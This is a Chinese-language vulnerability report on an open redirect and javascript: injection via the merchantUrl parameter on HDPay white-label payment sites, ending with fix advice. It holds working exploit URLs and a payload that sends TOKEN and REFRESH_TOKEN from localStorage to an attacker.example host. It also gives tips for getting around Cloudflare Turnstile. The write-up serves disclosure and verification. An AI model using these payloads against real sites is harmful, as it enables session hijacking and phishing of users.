# HDPay 系白标站 #/account/bind/success merchantUrl DOM output encoding validation / 开放重定向

## 一句话
`#/account/bind/success` 是未登录可渲染的前端成功页（`meta.loginReq=false`），它把 `query.merchantUrl`
直接赋给 `window.location.href`，无 scheme / host 白名单、无输出编码。点页面上的「返回游戏」即可在站点
origin 内执行任意 `javascript:`（读 `localStorage` 的 `TOKEN` / `REFRESH_TOKEN` → 会话劫持），或把受害者
导航到任意外域（钓鱼 / 伪造授权绑定页）。

同一份模板已在两家独立白标站的不同构建上复现，属**模板级**缺陷而非单站个案。

## 漏洞面（实测目标，两家白标站同模板）
- 入口：`https://<HOST>/pc.html`（仅一个 iframe）→ `/index.html`
- 前端：Vite 构建 SPA，hash 路由
- 站点#1（task#37）：脆弱 chunk `/static/js/success-54778397.js`（1272B，
  sha256 `2e234a49f97e840d89f867eb5ed0dde4f5496731bab702572458e0f081150fea`）
- 站点#2（task#40，2026-11-19）：脆弱 chunk `/assets/success-9d6c6752.js`（1186B，
  sha256 `9ddafedc3901…b226`），HTTP/2 200，响应无 CSP
  → chunk 目录（`static/js/` vs `assets/`）、文件名、字节数都随构建变化，**切勿写死**
- 关键代码（两站逐字一致）：
  ```js
  const s = o.query.merchantUrl;
  window.top && window.top.jumpHref && window.top.jumpHref(s),
  window.location.href = s            // 「返回游戏」的点击处理
  ```
- 路由：`/account/bind/success`，`meta: { loginReq: !1 }` → 未登录可达
  （运行时路由确为 `/account/bind/success`，不是 `/authorize_success`）

## 桌面端为什么要绕一圈
`/index.html` 内联脚本：
```js
if (!isMobile() && !isInIframe()) {
  window.location.href = '/pc.html';
  localStorage.setItem('_PC_URL_', window.location);   // 完整 URL 含 hash query
}
```
`/pc.html` 再用 iframe 加载 `_PC_URL_`。所以「桌面端 visit → 自动进 pc.html → iframe 内渲染成功页」，
payload 保存在 hash query 里不会丢。移动端 UA 直接加载。

## 前置条件
1. 受害者点开验证者构造的链接（无需登录）。
2. 受害者点成功页上的「返回游戏」。
3. 若目标是登录后才有 token：同一 origin 的 `localStorage` 存有 `TOKEN` / `REFRESH_TOKEN`
   （未登录时可见 `_TEMPLATE_KEY_` / `_PC_URL_` / `_IS_TMP_TOKEN_`），故 `javascript:` 即等价会话劫持。

## 复现步骤

### 0. 静态取证（无需浏览器）
```bash
H='https://<HOST>'
# index chunk 可能在 /static/js/ 或 /assets/
curl -s "$H/index.html" | grep -oE '((static/js)|(assets))/index-[A-Za-z0-9]+\.js'
curl -s "$H/<index-chunk>" | grep -oE 'success-[A-Za-z0-9]+\.js'
curl -s "$H/<chunk-dir>/success-<hash>.js" -o success_live.js
sha256sum success_live.js
grep -o 'merchantUrl' success_live.js
```
判据：chunk 中出现 `o.query.merchantUrl` 与 `window.location.href=s` 连续赋值，且全文无
`isLocalURL` / `^https?:` / host 白名单校验；顺带看响应头有没有 CSP。

### 1. 开放重定向
```
https://<HOST>/index.html#/account/bind/success?merchantUrl=http%3A%2F%2Fattacker.example%2Fphish
```
点「返回游戏」→ 顶层/iframe URL 变为 `http://attacker.example/phish`（监听端记录 GET）。

### 2. javascript: 同源执行
```
https://<HOST>/index.html#/account/bind/success?merchantUrl=javascript%3Avoid(document.body.setAttribute('data-pwn','yes'))
```
点「返回游戏」→ origin 内执行，`document.body.dataset.pwn === 'yes'`。

不碰真 token 的取证件（推荐，站点#2 即用此法）：
```
localStorage.setItem('_PROBE_','SENTINEL-TOKEN-abc123');
# merchantUrl=javascript:document.body.setAttribute('data-pwn',localStorage.getItem('_PROBE_'))
```
点击后回读 `document.body[data-pwn] === 'SENTINEL-TOKEN-abc123'` 即证明同源可读会话存储。

读会话版（登录态受害者）：
```
javascript:fetch('https://attacker.example/c?t='+localStorage.getItem('TOKEN')+'&r='+localStorage.getItem('REFRESH_TOKEN'))
```

### 3. 浏览器自动化（线上有 Cloudflare 挑战 / 出口代理 502 时）
两种实测情形与同一套办法：
- 站点#1：线上对 headless 下发 Cloudflare Turnstile，无法直接自动点击。
- 站点#2：记录代理在浏览器阶段整体 502，curl 直连正常。
统一做法：
1. `curl --noproxy '*'` 抓 `/index.html` + 全部 chunk（保持相对路径/目录结构）；
2. `python -m http.server` 托管镜像；
3. Playwright + Chromium 打开
   `http://127.0.0.1:<port>/index.html#/account/bind/success?merchantUrl=...`，点击「返回游戏」，
   读 `window.location.href` / `document.body.dataset`。
被回放 chunk 的 sha256 必须与线上一致，才可判定对线上成立（页面逻辑无服务端参与）。

## 多站点复现记录
| 站点 | chunk | 大小 | 动态验证 | 结论 |
|---|---|---|---|---|
| #1（task#37） | /static/js/success-54778397.js | 1272B | 111 chunk 本地镜像 + Playwright，外域跳转 + `data-pwn='yes-js-exec'` | 开放重定向 + 同源执行 |
| #2（task#40） | /assets/success-9d6c6752.js | 1186B | 线上 bundle 字节一致，本地镜像 Playwright，`data-pwn` 取回 SENTINEL | 同源执行（读 localStorage） |

## 判据汇总
| 观察点 | 成立表现 |
|---|---|
| 未登录渲染 | 出现「恭喜您! 您的账号已创建成功！/ 返回首页 / 返回游戏」 |
| 重定向 | 点击后 URL 变为任意外域（监听端记录 GET） |
| DOM 注入 | 点击后 origin 内脚本执行、能读回 localStorage |
| 影响面 | 登录态同域 localStorage 有 TOKEN/REFRESH_TOKEN → 会话劫持 |

## 常见失败原因
- 用 curl 直接打带 payload 的 URL：永远 200，sink 纯前端，必须跑浏览器；
- payload 放错位置：必须在 `#` 之后的 query 里，且整体 URL 编码；
- 桌面 UA 被 `/pc.html` iframe 包住，只看顶层 window 会以为没跳，需看 iframe 或等 `window.top.jumpHref`；
- headless 被 Turnstile 拦住 / 代理 502 → 改用静态镜像回放，别反复重试触发风控；
- **chunk 路径别猜死**：不同构建可能在 `/static/js/` 或 `/assets/`，文件名与字节数每次都变。

## 修复建议
对 `merchantUrl` 做 scheme 白名单（仅 `https:`）+ host 白名单，或用 `location.assign` 前校验同源；
最低限度拒绝 `javascript:` / `data:` / `vbscript:` 并做 HTML/JS 输出编码。另建议补 CSP 作为纵深防御。